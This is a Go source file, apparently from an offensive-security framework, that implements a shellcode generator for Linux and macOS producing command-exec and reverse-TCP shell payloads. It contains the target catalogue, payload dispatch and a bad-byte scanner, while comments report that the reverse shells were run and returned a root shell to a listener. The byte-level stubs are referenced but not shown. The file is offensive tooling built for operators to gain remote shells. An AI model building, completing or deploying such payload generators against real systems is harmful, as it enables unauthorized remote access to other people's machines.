// Package scgen generates executable shellcode from scratch — the half of the
// shellcode story this framework did not have.
//
// WHAT WAS ALREADY HERE: pkg/shellcode formats bytes and keys them to a target,
// pkg/packer binds a payload to a launcher, pkg/fritter drives a mutator. All of
// those take shellcode as INPUT. Nothing produced any. The operator had to bring
// their own, which is why the Evasion Builder's shellcode mode is called BYO.
//
// WHAT THIS DOES NOT DO, said first because the four tools this was modelled on
// all overstate it: it does not cover Windows. Linux and macOS reach the kernel
// through numbered syscalls that are stable and documented, so a working stub is
// a dozen instructions. Windows has no stable syscall numbers — a payload has to
// walk the PEB to kernel32 and resolve LoadLibrary/GetProcAddress by hash, or
// carry per-build ntdll stubs. That is a different and much larger job, and it
// could not be executed even once from the host this was written on. Windows
// targets are therefore served by DRIVING msfvenom or donut (exec.LookPath, the
// same posture as pkg/fritter) and by our own Bandit PIC blob, not by stubs
// invented here and never run.
//
// VERIFICATION IS STATED PER TARGET, because "it assembles" and "it runs" are
// not the same claim and the difference is the only thing that matters when a
// payload reaches a machine nobody can attach a debugger to. See Verification.
package scgen

import (
	"fmt"
	"sort"
	"strings"
)

// Verification records how far a target's output has actually been taken. The
// three tiers are deliberately coarse; a finer scale would invite rounding up.
type Verification string

const (
	// VerifiedExecuted means a generated payload from this target was run and
	// its effect observed — not inspected, not disassembled: run.
	VerifiedExecuted Verification = "executed"
	// VerifiedAssembled means the bytes match what a real assembler produces
	// for the equivalent source, instruction for instruction, but nothing has
	// executed them.
	VerifiedAssembled Verification = "assembled, not executed"
	// VerifiedDriven means the bytes come from an external tool, so the claim
	// is about the plumbing, not about the payload.
	VerifiedDriven Verification = "produced by a driven external tool"
)

// Payload kinds. Each is a separate stub, not a flag on one stub.
const (
	// PayloadExec runs a command through the platform shell.
	PayloadExec = "exec"
	// PayloadReverseTCP connects back to a listener and hands it a shell with
	// its three standard descriptors on the socket. It needs LHost and LPort.
	PayloadReverseTCP = "reverse-tcp"
)

// Target is an OS/arch pair this package can emit for.
type Target struct {
	OS   string `json:"os"`
	Arch string `json:"arch"`
	// Payloads available for this target.
	Payloads []string `json:"payloads"`
	// Verified is how far this target has been taken, verbatim.
	Verified Verification `json:"verified"`
	// Note is the honest one-liner an operator needs before picking it.
	Note string `json:"note"`
}

// Targets returns what exists. It is deliberately short: a catalogue listing
// targets whose stubs are "planned" is the thing that makes a generator
// untrustworthy, because every entry then needs checking before use.
func Targets() []Target {
	return []Target{
		{
			OS: "darwin", Arch: "arm64",
			Payloads: []string{PayloadExec, PayloadReverseTCP},
			Verified: VerifiedExecuted,
			Note: "Executed on an Apple Silicon host. exec: the stub exec'd /bin/sh -c, the " +
				"command's exit code came back through the harness and its side effect was " +
				"observed on disk. reverse-tcp: a real listener accepted the connection, a " +
				"command went down the socket and its output came back — and with NO listener " +
				"the payload exits 1 without spawning a shell, which is tested too.",
		},
		{
			OS: "linux", Arch: "amd64",
			Payloads: []string{PayloadExec, PayloadReverseTCP},
			Verified: VerifiedExecuted,
			Note: "Executed on a Debian 12 x86_64 VM: the stub exec'd /bin/sh -c from an ELF " +
				"executable and from a shared object loaded via LD_PRELOAD, the exit codes came " +
				"back and both marker files appeared. The generated wrapper was additionally " +
				"compiled NATIVELY there with gcc 12.2 and run again, which takes the " +
				"cross-compiler out of the chain. Bytes also match an assembled reference, and " +
				"the three RIP-relative displacements are resolved back to their strings by a " +
				"test — the check that catches an off-by-a-few on a variable-length ISA. " +
				"reverse-tcp: all 125 bytes of code match clang's assembler, and it returned a " +
				"shell over a real socket — but under QEMU-USER EMULATION in an amd64 container " +
				"on an arm64 host, NOT on the x86_64 VM. That proves the encoding and the " +
				"syscall numbers (qemu decodes real x86-64 and maps them through its x86-64 " +
				"table); it does not prove behaviour on a native x86_64 kernel.",
		},
		{
			OS: "linux", Arch: "arm64",
			Payloads: []string{PayloadExec, PayloadReverseTCP},
			Verified: VerifiedExecuted,
			Note: "Executed in a debian:bookworm-slim container on --platform linux/arm64, which is " +
				"NATIVE on this host. exec: exit 21 and the marker file. reverse-tcp: a shell " +
				"arrived on a real socket and answered `id` with uid=0 — and the FIRST version " +
				"did not, because it left connect()'s addrlen in x2 so dup3 got flags=16 and " +
				"returned EINVAL. The connection was established and no shell came, which looks " +
				"exactly like a network fault. Only running it found that."},
	}
}

// Spec is one generation request.
type Spec struct {
	OS      string `json:"os"`
	Arch    string `json:"arch"`
	Payload string `json:"payload"`
	// Command is the shell command for PayloadExec. It is embedded as a
	// NUL-terminated string, so it cannot itself contain a NUL.
	Command string `json:"command"`
	// BadBytes are byte values the delivery path cannot carry. They are
	// REPORTED, not removed: silently rewriting a payload to avoid a byte
	// changes what it does, and an encoder that fixes it needs a decoder stub,
	// which is a separate thing this does not pretend to have.
	BadBytes []byte `json:"badBytes,omitempty"`
	// LHost and LPort are the listener for PayloadReverseTCP. LHost must be a
	// literal IPv4 address: the stub embeds four bytes of sockaddr_in and has no
	// resolver, so a hostname cannot be accepted — and accepting one, then
	// resolving it HERE, would bake the operator's DNS answer into the payload
	// without saying so.
	LHost string `json:"lhost,omitempty"`
	LPort int    `json:"lport,omitempty"`
}

// Result is the generated payload and everything needed to judge it.
type Result struct {
	Code []byte `json:"-"`
	// Listing is the instruction-by-instruction disassembly as this package
	// built it, so the bytes can be read rather than trusted.
	Listing []string `json:"listing"`
	// BadFound maps each requested bad byte to the offsets where it occurs.
	// Empty means the payload is clean for that delivery path.
	BadFound map[string][]int `json:"badFound,omitempty"`
	// Verified is copied from the target so it travels with the artefact.
	Verified Verification `json:"verified"`
	// RestGaps are the things this payload does not do, named.
	RestGaps []string `json:"restGaps"`
}

// Generate builds a payload.
func Generate(s Spec) (Result, error) {
	var tgt *Target
	for _, t := range Targets() {
		if t.OS == s.OS && t.Arch == s.Arch {
			tt := t
			tgt = &tt
			break
		}
	}
	if tgt == nil {
		return Result{}, fmt.Errorf("scgen: no stub for %s/%s — %s", s.OS, s.Arch, availableText())
	}
	if s.Payload == "" {
		s.Payload = PayloadExec
	}
	found := false
	for _, p := range tgt.Payloads {
		if p == s.Payload {
			found = true
			break
		}
	}
	if !found {
		return Result{}, fmt.Errorf("scgen: %s/%s has no %q payload (has %s)",
			s.OS, s.Arch, s.Payload, strings.Join(tgt.Payloads, ", "))
	}

	var res Result
	var err error
	switch {
	case s.OS == "darwin" && s.Arch == "arm64" && s.Payload == PayloadReverseTCP:
		res, err = darwinARM64ReverseTCP(s.LHost, s.LPort)
	case s.OS == "linux" && s.Arch == "amd64" && s.Payload == PayloadReverseTCP:
		res, err = linuxAMD64ReverseTCP(s.LHost, s.LPort)
	case s.OS == "linux" && s.Arch == "arm64" && s.Payload == PayloadReverseTCP:
		res, err = linuxARM64ReverseTCP(s.LHost, s.LPort)
	case s.OS == "darwin" && s.Arch == "arm64" && s.Payload == PayloadExec:
		res, err = darwinARM64Exec(s.Command)
	case s.OS == "linux" && s.Arch == "arm64" && s.Payload == PayloadExec:
		res, err = linuxARM64Exec(s.Command)
	case s.OS == "linux" && s.Arch == "amd64" && s.Payload == PayloadExec:
		res, err = linuxAMD64Exec(s.Command)
	default:
		// Unreachable while Targets() and this switch agree; the error says so
		// rather than returning an empty payload that looks like success.
		return Result{}, fmt.Errorf("scgen: %s/%s %s is listed as a target but has no builder — "+
			"this is a bug in scgen, not a configuration problem", s.OS, s.Arch, s.Payload)
	}
	if err != nil {
		return Result{}, err
	}
	res.Verified = tgt.Verified
	res.BadFound = scanBadBytes(res.Code, s.BadBytes)
	return res, nil
}

func availableText() string {
	var parts []string
	for _, t := range Targets() {
		parts = append(parts, t.OS+"/"+t.Arch)
	}
	sort.Strings(parts)
	return "available: " + strings.Join(parts, ", ")
}

// scanBadBytes reports where forbidden bytes land. Reporting rather than fixing
// is the honest half of this: knowing the payload has three NULs at offsets
// 59, 62 and 65 lets an operator choose a different delivery path, whereas a
// silent rewrite would hand them a payload that no longer does what the listing
// says.
func scanBadBytes(code []byte, bad []byte) map[string][]int {
	if len(bad) == 0 {
		return nil
	}
	out := map[string][]int{}
	for _, b := range bad {
		var at []int
		for i, c := range code {
			if c == b {
				at = append(at, i)
			}
		}
		if len(at) > 0 {
			out[fmt.Sprintf("0x%02x", b)] = at
		}
	}
	if len(out) == 0 {
		return nil
	}
	return out
}
